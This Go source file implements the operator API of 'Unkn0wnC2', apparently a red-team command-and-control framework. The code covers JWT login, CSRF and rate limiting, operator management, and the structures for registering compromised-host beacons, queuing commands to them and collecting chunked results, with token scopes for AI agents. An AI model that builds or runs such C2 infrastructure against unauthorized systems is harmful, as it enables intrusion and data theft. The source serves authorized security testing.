// Package main implements the HTTPS API for the Unkn0wnC2 Master Server.
// This provides RESTful endpoints for operator management, DNS server coordination,
// and beacon/task orchestration across distributed DNS C2 servers.
package main

import (
	"bytes"
	"compress/gzip"
	"crypto/sha256"
	"crypto/subtle"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"mime"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/golang-jwt/jwt/v5"
	"github.com/gorilla/mux"
)

const maxAPIRequestBodyBytes = 4 << 20 // 4 MiB

func securityHeadersMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("X-Frame-Options", "DENY")
		w.Header().Set("X-Content-Type-Options", "nosniff")
		w.Header().Set("Referrer-Policy", "no-referrer")
		w.Header().Set("Content-Security-Policy", "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; connect-src 'self' wss:; object-src 'none'; base-uri 'self'; form-action 'self'; frame-ancestors 'none'")
		next.ServeHTTP(w, r)
	})
}

// APIServer wraps the HTTP server and provides API functionality
type APIServer struct {
	db                       *MasterDatabase
	config                   Config
	jwtSecret                []byte
	authLimiter              *RateLimiter // Rate limiter for auth endpoints
	apiLimiter               *RateLimiter // Rate limiter for API endpoints
	dnsLimiter               *RateLimiter // Rate limiter for DNS server endpoints
	trustedProxyNets         []*net.IPNet
	dnsServerDomainCache     map[string]string // key: server ID, value: domain
	dnsServerDomainCacheMu   sync.RWMutex
	dnsServerDomainCacheTime time.Time
}

// NewAPIServer creates a new API server instance
func NewAPIServer(db *MasterDatabase, config Config) *APIServer {
	trustedProxyNets := make([]*net.IPNet, 0, len(config.TrustedProxyCIDRs))
	for _, cidr := range config.TrustedProxyCIDRs {
		if _, network, err := net.ParseCIDR(cidr); err == nil {
			trustedProxyNets = append(trustedProxyNets, network)
		}
	}

	api := &APIServer{
		db:                   db,
		config:               config,
		jwtSecret:            []byte(config.JWTSecret),
		authLimiter:          NewRateLimiter(5, time.Minute),    // 5 login attempts per minute
		apiLimiter:           NewRateLimiter(300, time.Minute),  // 300 API requests per minute (UI plus hosted MCP agents)
		dnsLimiter:           NewRateLimiter(1000, time.Minute), // 1000 DNS server API calls per minute
		trustedProxyNets:     trustedProxyNets,
		dnsServerDomainCache: make(map[string]string),
	}
	// WebSocket broadcasts are filtered per client by engagement ownership.
	wsScopeResolver = api.resolveWSMessageScope
	return api
}

func (api *APIServer) isTrustedProxy(ip net.IP) bool {
	for _, network := range api.trustedProxyNets {
		if network.Contains(ip) {
			return true
		}
	}
	return false
}

// clientIP returns the first untrusted hop, walking forwarding headers from the
// socket peer toward the client. Headers are ignored unless the immediate peer
// is explicitly configured as a trusted proxy.
func (api *APIServer) clientIP(r *http.Request) string {
	host := r.RemoteAddr
	if parsed, _, err := net.SplitHostPort(host); err == nil {
		host = parsed
	}
	peer := net.ParseIP(host)
	if peer == nil || !api.isTrustedProxy(peer) {
		return host
	}

	var hops []string
	for _, value := range r.Header.Values("X-Forwarded-For") {
		for _, hop := range strings.Split(value, ",") {
			hops = append(hops, strings.TrimSpace(hop))
		}
	}
	if len(hops) == 0 {
		if realIP := strings.TrimSpace(r.Header.Get("X-Real-IP")); realIP != "" {
			hops = append(hops, realIP)
		}
	}
	for i := len(hops) - 1; i >= 0; i-- {
		ip := net.ParseIP(hops[i])
		if ip == nil {
			continue
		}
		host = ip.String()
		if !api.isTrustedProxy(ip) {
			return host
		}
	}
	return host
}

func requireRoles(roles ...string) func(http.Handler) http.Handler {
	allowed := make(map[string]struct{}, len(roles))
	for _, role := range roles {
		allowed[role] = struct{}{}
	}
	return func(next http.Handler) http.Handler {
		return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if _, ok := allowed[r.Header.Get("X-Operator-Role")]; !ok {
				w.Header().Set("Content-Type", "application/json")
				w.WriteHeader(http.StatusForbidden)
				_ = json.NewEncoder(w).Encode(ErrorResponse{
					Error:   http.StatusText(http.StatusForbidden),
					Message: "insufficient permissions",
				})
				return
			}
			next.ServeHTTP(w, r)
		})
	}
}

// Claims represents JWT token claims
type Claims struct {
	OperatorID string `json:"operator_id"`
	Username   string `json:"username"`
	Role       string `json:"role"`
	JTI        string `json:"jti"` // JWT ID for token revocation
	jwt.RegisteredClaims
}

// RateLimiter implements a token bucket rate limiter per IP address
type RateLimiter struct {
	visitors map[string]*Visitor
	mu       sync.RWMutex
	rate     int           // requests per window
	window   time.Duration // time window
}

// Visitor tracks rate limit state for a single IP
type Visitor struct {
	tokens     int
	lastUpdate time.Time
	mu         sync.Mutex
}

// NewRateLimiter creates a new rate limiter
// rate: maximum requests per window
// window: time window duration (e.g., 1 minute)
func NewRateLimiter(rate int, window time.Duration) *RateLimiter {
	rl := &RateLimiter{
		visitors: make(map[string]*Visitor),
		rate:     rate,
		window:   window,
	}

	// Cleanup old visitors every 5 minutes
	go func() {
		ticker := time.NewTicker(5 * time.Minute)
		defer ticker.Stop()
		for range ticker.C {
			rl.cleanup()
		}
	}()

	return rl
}

// getVisitor returns the visitor for an IP, creating if needed
func (rl *RateLimiter) getVisitor(ip string) *Visitor {
	rl.mu.Lock()
	defer rl.mu.Unlock()

	visitor, exists := rl.visitors[ip]
	if !exists {
		visitor = &Visitor{
			tokens:     rl.rate,
			lastUpdate: time.Now(),
		}
		rl.visitors[ip] = visitor
	}

	return visitor
}

// Allow checks if a request from the IP should be allowed
func (rl *RateLimiter) Allow(ip string) bool {
	visitor := rl.getVisitor(ip)
	visitor.mu.Lock()
	defer visitor.mu.Unlock()

	now := time.Now()
	elapsed := now.Sub(visitor.lastUpdate)

	// Refill tokens based on elapsed time
	if elapsed >= rl.window {
		visitor.tokens = rl.rate
		visitor.lastUpdate = now
	}

	if visitor.tokens > 0 {
		visitor.tokens--
		return true
	}

	return false
}

// cleanup removes old visitors to prevent memory leak
func (rl *RateLimiter) cleanup() {
	rl.mu.Lock()
	defer rl.mu.Unlock()

	cutoff := time.Now().Add(-10 * time.Minute)
	toDelete := []string{}

	// First pass: identify visitors to delete (without holding individual locks)
	for ip, visitor := range rl.visitors {
		visitor.mu.Lock()
		if visitor.lastUpdate.Before(cutoff) {
			toDelete = append(toDelete, ip)
		}
		visitor.mu.Unlock()
	}

	// Second pass: delete identified visitors
	for _, ip := range toDelete {
		delete(rl.visitors, ip)
	}
}

// Response structures

type ErrorResponse struct {
	Error   string `json:"error"`
	Message string `json:"message,omitempty"`
}

type SuccessResponse struct {
	Success bool        `json:"success"`
	Message string      `json:"message,omitempty"`
	Data    interface{} `json:"data,omitempty"`
}

type LoginRequest struct {
	Username string `json:"username"`
	Password string `json:"password"`
}

type LoginResponse struct {
	Token     string    `json:"token"`
	ExpiresAt time.Time `json:"expires_at"`
	Operator  struct {
		ID       string `json:"id"`
		Username string `json:"username"`
		Role     string `json:"role"`
	} `json:"operator"`
}

type DNSServerCheckinRequest struct {
	DNSServerID string                 `json:"dns_server_id"`
	APIKey      string                 `json:"api_key"`
	Status      string                 `json:"status"`
	Stats       map[string]interface{} `json:"stats"`
}

type BeaconReportRequest struct {
	DNSServerID string `json:"dns_server_id"`
	APIKey      string `json:"api_key"`
	// Transport is how the beacon reached the listener: empty or "dns" when the
	// listener does not say, "http"/"dual" when it came in over HTTP. ListenerName
	// is the malleable profile that served it.
	Transport    string `json:"transport,omitempty"`
	ListenerName string `json:"listener_name,omitempty"`
	Beacon       struct {
		ID                string    `json:"id"`
		Hostname          string    `json:"hostname"`
		Username          string    `json:"username"`
		OS                string    `json:"os"`
		Arch              string    `json:"arch"`
		IPAddress         string    `json:"ip_address"`
		FirstSeen         time.Time `json:"first_seen"`
		LastSeen          time.Time `json:"last_seen"`
		BeaconName        string    `json:"beacon_name,omitempty"`
		PayloadFormat     string    `json:"payload_format,omitempty"`
		Encoding          string    `json:"encoding,omitempty"`
		RegistrationStage *int      `json:"registration_stage,omitempty"`
	} `json:"beacon"`
}

type TaskCreateRequest struct {
	BeaconID string `json:"beacon_id"`
	Command  string `json:"command"`
}

type ResultSubmitRequest struct {
	DNSServerID string `json:"dns_server_id"`
	APIKey      string `json:"api_key"`
	TaskID      string `json:"task_id"`
	BeaconID    string `json:"beacon_id"`
	ChunkIndex  int    `json:"chunk_index"`
	TotalChunks int    `json:"total_chunks"`
	Data        string `json:"data"`
}

type TaskProgressRequest struct {
	DNSServerID    string `json:"dns_server_id"`
	APIKey         string `json:"api_key"`
	TaskID         string `json:"task_id"`
	BeaconID       string `json:"beacon_id"`
	ReceivedChunks int    `json:"received_chunks"`
	TotalChunks    int    `json:"total_chunks"`
	Status         string `json:"status"` // "receiving", "assembling", "complete"
}

// Middleware

// isLargeUploadRoute reports whether the request targets an endpoint that
// enforces its own, larger body limit after authentication. Cover-site uploads
// legitimately carry a payload-sized image, so the global 4 MiB cap cannot apply;
// the path is exact and the handler still bounds the body.
func isLargeUploadRoute(r *http.Request) bool {
	if r.Method != http.MethodPost {
		return false
	}
	return strings.HasPrefix(r.URL.Path, "/api/http/profiles/") && strings.HasSuffix(r.URL.Path, "/site")
}

// requestBodyLimitMiddleware bounds every API request before authentication or
// JSON decoding. This includes the public login and listener registration paths.
func (api *APIServer) requestBodyLimitMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Body == nil || (r.Method != http.MethodPost && r.Method != http.MethodPut &&
			r.Method != http.MethodPatch && r.Method != http.MethodDelete) {
			next.ServeHTTP(w, r)
			return
		}
		if isLargeUploadRoute(r) {
			// Bound before auth so an unauthenticated client cannot stream
			// unbounded data at this path; the handler applies the same limit
			// again after authorization.
			if r.ContentLength > maxSiteUploadBody {
				api.sendError(w, http.StatusRequestEntityTooLarge, "request body too large")
				return
			}
			r.Body = http.MaxBytesReader(w, r.Body, maxSiteUploadBody)
			next.ServeHTTP(w, r)
			return
		}
		if r.ContentLength > maxAPIRequestBodyBytes {
			api.sendError(w, http.StatusRequestEntityTooLarge, "request body too large")
			return
		}
		body, err := io.ReadAll(io.LimitReader(r.Body, maxAPIRequestBodyBytes+1))
		_ = r.Body.Close()
		if err != nil {
			api.sendError(w, http.StatusBadRequest, "failed to read request body")
			return
		}
		if len(body) > maxAPIRequestBodyBytes {
			api.sendError(w, http.StatusRequestEntityTooLarge, "request body too large")
			return
		}
		r.Body = io.NopCloser(bytes.NewReader(body))
		next.ServeHTTP(w, r)
	})
}

// loggingMiddleware logs all API requests
func (api *APIServer) loggingMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		start := time.Now()

		// Call the next handler
		next.ServeHTTP(w, r)

		// Log request
		if api.config.Debug {
			fmt.Printf("[API] %s %s - %s - %v\n",
				r.Method,
				r.RequestURI,
				r.RemoteAddr,
				time.Since(start))
		}
	})
}

// rateLimitMiddleware provides rate limiting based on IP address
func (api *APIServer) rateLimitMiddleware(limiter *RateLimiter) func(http.Handler) http.Handler {
	return func(next http.Handler) http.Handler {
		return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			ip := api.clientIP(r)

			// Check rate limit
			if !limiter.Allow(ip) {
				w.Header().Set("Content-Type", "application/json")
				w.Header().Set("Retry-After", "60") // Suggest retry after 60 seconds
				w.WriteHeader(http.StatusTooManyRequests)
				json.NewEncoder(w).Encode(ErrorResponse{
					Error:   "rate_limit_exceeded",
					Message: "Too many requests. Please try again later.",
				})
				return
			}

			next.ServeHTTP(w, r)
		})
	}
}

// csrfMiddleware validates CSRF tokens for state-changing requests (POST/PUT/DELETE/PATCH)
// This protects against Cross-Site Request Forgery attacks
func (api *APIServer) csrfMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		// Only check CSRF for state-changing methods
		if r.Method == "POST" || r.Method == "PUT" || r.Method == "DELETE" || r.Method == "PATCH" {
			// Header-authenticated requests are exempt: authMiddleware now resolves
			// them from the bearer token, never the cookie, so there is no ambient
			// session for CSRF to protect.
			if r.Header.Get("Authorization") != "" {
				next.ServeHTTP(w, r)
				return
			}

			// Get CSRF token from cookie
			csrfCookie, err := r.Cookie("csrf_token")
			if err != nil {
				api.sendError(w, http.StatusForbidden, "missing CSRF token")
				return
			}

			// Get CSRF token from request header
			csrfHeader := r.Header.Get("X-CSRF-Token")
			if csrfHeader == "" {
				api.sendError(w, http.StatusForbidden, "missing CSRF token in header")
				return
			}

			if subtle.ConstantTimeCompare([]byte(csrfCookie.Value), []byte(csrfHeader)) != 1 {
				api.sendError(w, http.StatusForbidden, "invalid CSRF token")
				return
			}
		}

		next.ServeHTTP(w, r)
	})
}

// authMiddleware validates JWT tokens for operator endpoints
func (api *APIServer) authMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var tokenString string

		// An explicit Authorization header always wins over the ambient session
		// cookie. Preferring the cookie meant a browser request that carried both
		// was authenticated as the cookie's operator, so a scoped token could be
		// silently widened to a full admin session (confused deputy). Clients that
		// present a token get that token's authority, nothing more.
		if authHeader := r.Header.Get("Authorization"); authHeader != "" {
			parts := strings.SplitN(authHeader, " ", 2)
			if len(parts) != 2 || !strings.EqualFold(parts[0], "Bearer") {
				api.sendError(w, http.StatusUnauthorized, "invalid authorization format")
				return
			}
			tokenString = strings.TrimSpace(parts[1])
		} else if cookie, err := r.Cookie("session_token"); err == nil {
			tokenString = cookie.Value
		} else {
			api.sendError(w, http.StatusUnauthorized, "missing authorization")
			return
		}

		if tokenString == "" {
			api.sendError(w, http.StatusUnauthorized, "missing token")
			return
		}

		// Parse and validate token
		claims := &Claims{}
		token, err := jwt.ParseWithClaims(tokenString, claims, func(token *jwt.Token) (interface{}, error) {
			// Validate signing method
			if _, ok := token.Method.(*jwt.SigningMethodHMAC); !ok {
				return nil, fmt.Errorf("unexpected signing method: %v", token.Header["alg"])
			}
			return api.jwtSecret, nil
		})

		if err != nil || !token.Valid {
			api.sendError(w, http.StatusUnauthorized, "invalid token")
			return
		}

		// Require a live persisted session, matching its owner and JTI. This
		// deliberately bypasses revocation caches so external/password revocations
		// take effect on the next request.
		if !api.websocketSessionAuthorized(claims) {
			api.sendError(w, http.StatusUnauthorized, "session is unavailable")
			return
		}

		// Resolve authorization state from the database on every request. JWT role
		// claims are a login-time snapshot; using them directly would let a disabled
		// or demoted operator retain access until token expiry.
		operator, err := api.db.GetOperator(claims.OperatorID)
		if err != nil || operator.ID == "" || !operator.IsActive {
			api.sendError(w, http.StatusUnauthorized, "operator account is unavailable")
			return
		}

		// Token-scoped sessions (the MCP surface) carry capabilities. Cookie
		// sessions have kind="" and keep their existing role-based access.
		meta, err := api.db.GetSessionMeta(claims.JTI)
		if err != nil {
			api.sendError(w, http.StatusInternalServerError, "authorization lookup failed")
			return
		}
		r.Header.Set("X-Session-Kind", meta.Kind)
		if meta.Kind == "mcp" {
			if meta.Revoked || (meta.ExpiresAt > 0 && time.Now().Unix() > meta.ExpiresAt) {
				api.sendError(w, http.StatusUnauthorized, "token revoked or expired")
				return
			}
			if need := requiredCapability(r.Method, r.URL.Path); !hasCapability(meta.Caps, need) {
				api.sendError(w, http.StatusForbidden, "token lacks capability: "+need)
				return
			}
			r.Header.Set("X-Egress", meta.Egress)
			r.Header.Set("X-Engagement-ID", meta.EngagementID)
			if hasCapability(meta.Caps, "admin") {
				r.Header.Set("X-Token-Admin", "1")
			}
		}

		// Add current operator state to request headers for handlers to use.
		r = r.WithContext(r.Context())
		r.Header.Set("X-Operator-ID", operator.ID)
		r.Header.Set("X-Operator-Username", operator.Username)
		r.Header.Set("X-Operator-Role", operator.Role)
		r.Header.Set("X-JWT-ID", claims.JTI) // Add JTI for logout handler

		next.ServeHTTP(w, r)
	})
}

// dnsServerAuthMiddleware validates DNS server API keys
func (api *APIServer) dnsServerAuthMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		// Extract DNS server ID and API key from request
		var dnsServerID, apiKey string

		// Try to get from JSON body (read and restore)
		if r.Method == http.MethodPost || r.Method == http.MethodPut {
			// Read the body
			bodyBytes, err := io.ReadAll(r.Body)
			if err != nil {
				api.sendError(w, http.StatusBadRequest, "failed to read request body")
				return
			}
			r.Body.Close()

			// Parse to get auth info
			var authData struct {
				DNSServerID string `json:"dns_server_id"` // Used by most endpoints
				ServerID    string `json:"server_id"`     // Used by registration endpoint
				APIKey      string `json:"api_key"`
			}
			if err := json.Unmarshal(bodyBytes, &authData); err != nil {
				api.sendError(w, http.StatusBadRequest, "invalid request body")
				return
			}

			// Support both dns_server_id and server_id (for registration)
			dnsServerID = authData.DNSServerID
			if dnsServerID == "" {
				dnsServerID = authData.ServerID
			}
			apiKey = authData.APIKey

			// Restore the body for the handler to read
			r.Body = io.NopCloser(bytes.NewBuffer(bodyBytes))
		} else {
			// Header credentials keep newly generated GET URLs out of access logs.
			// Retain query authentication for older peers, but never allow a
			// conflicting query identity to differ from the authenticated header.
			queryID := r.URL.Query().Get("dns_server_id")
			dnsServerID = r.Header.Get("X-DNS-Server-ID")
			if dnsServerID != "" && queryID != "" && dnsServerID != queryID {
				api.sendError(w, http.StatusUnauthorized, "conflicting server identity")
				return
			}
			if dnsServerID == "" {
				dnsServerID = queryID
			}
			apiKey = r.Header.Get("X-DNS-Server-API-Key")
			if apiKey == "" {
				apiKey = r.URL.Query().Get("api_key")
			}
		}

		if dnsServerID == "" || apiKey == "" {
			api.sendError(w, http.StatusUnauthorized, "missing dns_server_id or api_key")
			return
		}

		// Verify API key
		valid, err := api.db.VerifyDNSServerAPIKey(dnsServerID, apiKey)
		if err != nil {
			api.sendError(w, http.StatusInternalServerError, "authentication error")
			return
		}

		if !valid {
			api.sendError(w, http.StatusUnauthorized, "invalid credentials")
			return
		}

		// Store DNS server ID in header for handler
		r.Header.Set("X-DNS-Server-ID", dnsServerID)

		next.ServeHTTP(w, r)
	})
}

// Helper methods

func (api *APIServer) sendError(w http.ResponseWriter, status int, message string) {
	w.Header().Set("Content-Type", "application/json")
	w.Header().Set("Cache-Control", "no-store")
	w.WriteHeader(status)
	json.NewEncoder(w).Encode(ErrorResponse{
		Error:   http.StatusText(status),
		Message: message,
	})
}

func (api *APIServer) sendSuccess(w http.ResponseWriter, message string, data interface{}) {
	w.Header().Set("Content-Type", "application/json")
	w.Header().Set("Cache-Control", "no-store")
	w.WriteHeader(http.StatusOK)
	json.NewEncoder(w).Encode(SuccessResponse{
		Success: true,
		Message: message,
		Data:    data,
	})
}

func (api *APIServer) sendJSON(w http.ResponseWriter, data interface{}) {
	w.Header().Set("Content-Type", "application/json")
	w.Header().Set("Cache-Control", "no-store")
	w.WriteHeader(http.StatusOK)
	json.NewEncoder(w).Encode(data)
}

// Authentication Endpoints

// handleLogin authenticates an operator and returns a JWT token
func (api *APIServer) handleLogin(w http.ResponseWriter, r *http.Request) {
	var req LoginRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		fmt.Printf("[API] Failed to decode login request: %v\n", err)
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	fmt.Printf("[API] Login attempt for user: %s\n", req.Username)

	// Verify credentials
	operatorID, role, verifiedPasswordHash, err := api.db.VerifyOperatorCredentialsSnapshot(req.Username, req.Password)
	if err != nil {
		fmt.Printf("[API] Credential verification failed: %v\n", err)
		api.sendError(w, http.StatusUnauthorized, "invalid credentials")

		// Log failed login attempt
		api.db.LogAuditEvent("", "login_failed", "operator", req.Username,
			fmt.Sprintf("Failed login attempt for username: %s", req.Username),
			r.RemoteAddr)
		return
	}

	fmt.Printf("[API] Credentials verified for user: %s (ID: %s)\n", req.Username, operatorID)

	// Generate JWT token with unique JTI (JWT ID) for revocation support
	jti := generateID()
	expiresAt := time.Now().Add(time.Duration(api.config.SessionTimeout) * time.Minute)
	claims := &Claims{
		OperatorID: operatorID,
		Username:   req.Username,
		Role:       role,
		JTI:        jti,
		RegisteredClaims: jwt.RegisteredClaims{
			ExpiresAt: jwt.NewNumericDate(expiresAt),
			IssuedAt:  jwt.NewNumericDate(time.Now()),
			Issuer:    "unkn0wnc2-master",
		},
	}

	token := jwt.NewWithClaims(jwt.SigningMethodHS256, claims)
	tokenString, err := token.SignedString(api.jwtSecret)
	if err != nil {
		fmt.Printf("[API] Failed to sign JWT token: %v\n", err)
		api.sendError(w, http.StatusInternalServerError, "failed to generate token")
		return
	}

	fmt.Printf("[API] JWT token generated for user: %s\n", req.Username)

	// Create session record in database for revocation support
	// Note: Use SHA256 for token hash (not bcrypt) since JWT tokens exceed bcrypt's 72-byte limit
	sessionID := generateID()
	tokenHash := sha256Hash(tokenString)
	err = api.db.CreateSessionForVerifiedCredentials(sessionID, operatorID, verifiedPasswordHash, jti, tokenHash, r.RemoteAddr, r.UserAgent(), expiresAt.Unix())
	if err != nil {
		if errors.Is(err, ErrCredentialsChanged) {
			api.sendError(w, http.StatusUnauthorized, "credentials changed; please log in again")
			api.db.LogAuditEvent("", "login_failed", "operator", req.Username,
				"Credentials changed during login", r.RemoteAddr)
			return
		}
		fmt.Printf("[API] Failed to create session: %v\n", err)
		api.sendError(w, http.StatusInternalServerError, "failed to create session")
		return
	}

	fmt.Printf("[API] Session created successfully for user: %s\n", req.Username)

	// Log successful login
	api.db.LogAuditEvent(operatorID, "login_success", "operator", operatorID,
		fmt.Sprintf("Successful login for %s", req.Username), r.RemoteAddr)

	// Set JWT as httpOnly secure cookie for better security (XSS protection)
	http.SetCookie(w, &http.Cookie{
		Name:     "session_token",
		Value:    tokenString,
		Path:     "/",
		HttpOnly: true,                    // Prevent JavaScript access (XSS protection)
		Secure:   true,                    // HTTPS only
		SameSite: http.SameSiteStrictMode, // CSRF protection
		Expires:  expiresAt,
	})

	// Generate CSRF token for additional protection
	csrfToken := generateID()
	http.SetCookie(w, &http.Cookie{
		Name:     "csrf_token",
		Value:    csrfToken,
		Path:     "/",
		HttpOnly: false, // JavaScript needs to read this
		Secure:   true,
		SameSite: http.SameSiteStrictMode,
		Expires:  expiresAt,
	})

	// Return success response (no token in JSON for security)
	response := LoginResponse{
		Token:     "", // No longer return token in response body
		ExpiresAt: expiresAt,
	}
	response.Operator.ID = operatorID
	response.Operator.Username = req.Username
	response.Operator.Role = role

	api.sendJSON(w, response)
}

// handleLogout invalidates the operator's session
func (api *APIServer) handleLogout(w http.ResponseWriter, r *http.Request) {
	operatorID := r.Header.Get("X-Operator-ID")
	username := r.Header.Get("X-Operator-Username")
	jti := r.Header.Get("X-JWT-ID")

	// Revoke the session by JTI
	if jti != "" {
		if err := api.db.RevokeSessionByJTI(jti); err != nil {
			api.sendError(w, http.StatusInternalServerError, "failed to revoke session")
			return
		}
	}

	// Clear cookies
	http.SetCookie(w, &http.Cookie{
		Name:     "session_token",
		Value:    "",
		Path:     "/",
		HttpOnly: true,
		Secure:   true,
		SameSite: http.SameSiteStrictMode,
		MaxAge:   -1, // Delete cookie immediately
	})
	http.SetCookie(w, &http.Cookie{
		Name:     "csrf_token",
		Value:    "",
		Path:     "/",
		HttpOnly: false,
		Secure:   true,
		SameSite: http.SameSiteStrictMode,
		MaxAge:   -1, // Delete cookie immediately
	})

	// Log logout
	api.db.LogAuditEvent(operatorID, "logout", "operator", operatorID,
		fmt.Sprintf("Logout for %s", username), r.RemoteAddr)

	api.sendSuccess(w, "logged out successfully", nil)
}

// handleCurrentUser returns the current authenticated user's information
func (api *APIServer) handleCurrentUser(w http.ResponseWriter, r *http.Request) {
	operatorID := r.Header.Get("X-Operator-ID")
	username := r.Header.Get("X-Operator-Username")
	role := r.Header.Get("X-Operator-Role")

	if operatorID == "" {
		api.sendError(w, http.StatusUnauthorized, "no authenticated user")
		return
	}

	// Return current user info
	userData := map[string]interface{}{
		"id":       operatorID,
		"username": username,
		"role":     role,
	}

	// A token-scoped session also gets its own metadata: capabilities, egress
	// level and engagement binding. MCP servers read this to decide which tools
	// to expose and how much result text to return.
	if r.Header.Get("X-Session-Kind") == "mcp" {
		if meta, err := api.db.GetSessionMeta(r.Header.Get("X-JWT-ID")); err == nil {
			userData["token"] = map[string]interface{}{
				"name":          meta.Name,
				"caps":          meta.Caps,
				"egress":        meta.Egress,
				"engagement_id": meta.EngagementID,
				"expires_at":    meta.ExpiresAt,
			}
		}
	}

	api.sendSuccess(w, "current user retrieved", userData)
}

// User Management Endpoints

// handleListOperators returns all operator accounts
func (api *APIServer) handleListOperators(w http.ResponseWriter, r *http.Request) {
	operators, err := api.db.GetAllOperators()
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve operators")
		return
	}

	api.sendSuccess(w, "operators retrieved", operators)
}

// handleGetOperator retrieves a single operator
func (api *APIServer) handleGetOperator(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	operatorID := vars["id"]

	operator, err := api.db.GetOperator(operatorID)
	if err != nil {
		api.sendError(w, http.StatusNotFound, "operator not found")
		return
	}

	api.sendSuccess(w, "operator retrieved", operator)
}

// handleCreateOperator creates a new operator account
func (api *APIServer) handleCreateOperator(w http.ResponseWriter, r *http.Request) {
	// Only admins can create operators
	role := r.Header.Get("X-Operator-Role")
	if role != "admin" {
		api.sendError(w, http.StatusForbidden, "insufficient permissions")
		return
	}

	var req struct {
		Username string `json:"username"`
		Password string `json:"password"`
		Role     string `json:"role"`
		Email    string `json:"email"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	// Validate required fields
	if req.Username == "" || req.Password == "" || req.Role == "" {
		api.sendError(w, http.StatusBadRequest, "username, password, and role are required")
		return
	}

	// Validate role
	if req.Role != "admin" && req.Role != "operator" && req.Role != "viewer" {
		api.sendError(w, http.StatusBadRequest, "invalid role (must be admin, operator, or viewer)")
		return
	}

	// Check if username already exists
	exists, err := api.db.CheckUsernameExists(req.Username)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to check username")
		return
	}
	if exists {
		api.sendError(w, http.StatusConflict, "username already exists")
		return
	}

	// Generate operator ID
	operatorID := generateID()

	// Create operator
	if err := api.db.CreateOperator(operatorID, req.Username, req.Password, req.Role, req.Email); err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to create operator")
		return
	}

	// Log audit event
	currentOperatorID := r.Header.Get("X-Operator-ID")
	api.db.LogAuditEvent(currentOperatorID, "operator_created", "operator", operatorID,
		fmt.Sprintf("Created operator: %s (role: %s)", req.Username, req.Role), r.RemoteAddr)

	api.sendSuccess(w, "operator created successfully", map[string]string{"id": operatorID})
}

// handleUpdateOperator updates operator details
func (api *APIServer) handleUpdateOperator(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	operatorID := vars["id"]

	// Check permissions
	currentOperatorID := r.Header.Get("X-Operator-ID")
	currentRole := r.Header.Get("X-Operator-Role")

	// Operators can only update themselves, admins can update anyone
	if currentRole != "admin" && currentOperatorID != operatorID {
		api.sendError(w, http.StatusForbidden, "insufficient permissions")
		return
	}

	var req struct {
		Username string `json:"username"`
		Role     string `json:"role"`
		Email    string `json:"email"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	// Validate role if provided
	if req.Role != "" && req.Role != "admin" && req.Role != "operator" && req.Role != "viewer" {
		api.sendError(w, http.StatusBadRequest, "invalid role")
		return
	}

	// Non-admins cannot change role
	if currentRole != "admin" && req.Role != "" {
		api.sendError(w, http.StatusForbidden, "cannot change your own role")
		return
	}

	// Update operator
	if err := api.db.UpdateOperator(operatorID, req.Username, req.Role, req.Email); err != nil {
		if errors.Is(err, ErrLastActiveAdmin) {
			api.sendError(w, http.StatusBadRequest, err.Error())
			return
		}
		api.sendError(w, http.StatusInternalServerError, "failed to update operator")
		return
	}

	// Log audit event
	api.db.LogAuditEvent(currentOperatorID, "operator_updated", "operator", operatorID,
		fmt.Sprintf("Updated operator: %s", req.Username), r.RemoteAddr)

	api.sendSuccess(w, "operator updated successfully", nil)
}

// handleChangePassword changes an operator's password
func (api *APIServer) handleChangePassword(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	operatorID := vars["id"]

	// Check permissions
	currentOperatorID := r.Header.Get("X-Operator-ID")
	currentRole := r.Header.Get("X-Operator-Role")

	// Operators can only change their own password, admins can change anyone's
	if currentRole != "admin" && currentOperatorID != operatorID {
		api.sendError(w, http.StatusForbidden, "insufficient permissions")
		return
	}

	var req struct {
		CurrentPassword string `json:"current_password"`
		NewPassword     string `json:"new_password"`
	}

	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	if req.NewPassword == "" {
		api.sendError(w, http.StatusBadRequest, "new password is required")
		return
	}

	// If not admin, verify current password
	if currentRole != "admin" {
		// Get current operator's username
		operator, err := api.db.GetOperator(currentOperatorID)
		if err != nil {
			api.sendError(w, http.StatusInternalServerError, "failed to verify credentials")
			return
		}

		// Verify current password
		_, _, err = api.db.VerifyOperatorCredentials(operator.Username, req.CurrentPassword)
		if err != nil {
			api.sendError(w, http.StatusUnauthorized, "current password is incorrect")
			return
		}
	}

	// Update password
	if err := api.db.UpdateOperatorPassword(operatorID, req.NewPassword); err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to update password")
		return
	}

	// Log audit event
	api.db.LogAuditEvent(currentOperatorID, "password_changed", "operator", operatorID,
		"Password changed", r.RemoteAddr)

	api.sendSuccess(w, "password changed successfully", nil)
}

// handleDeleteOperator deletes an operator account
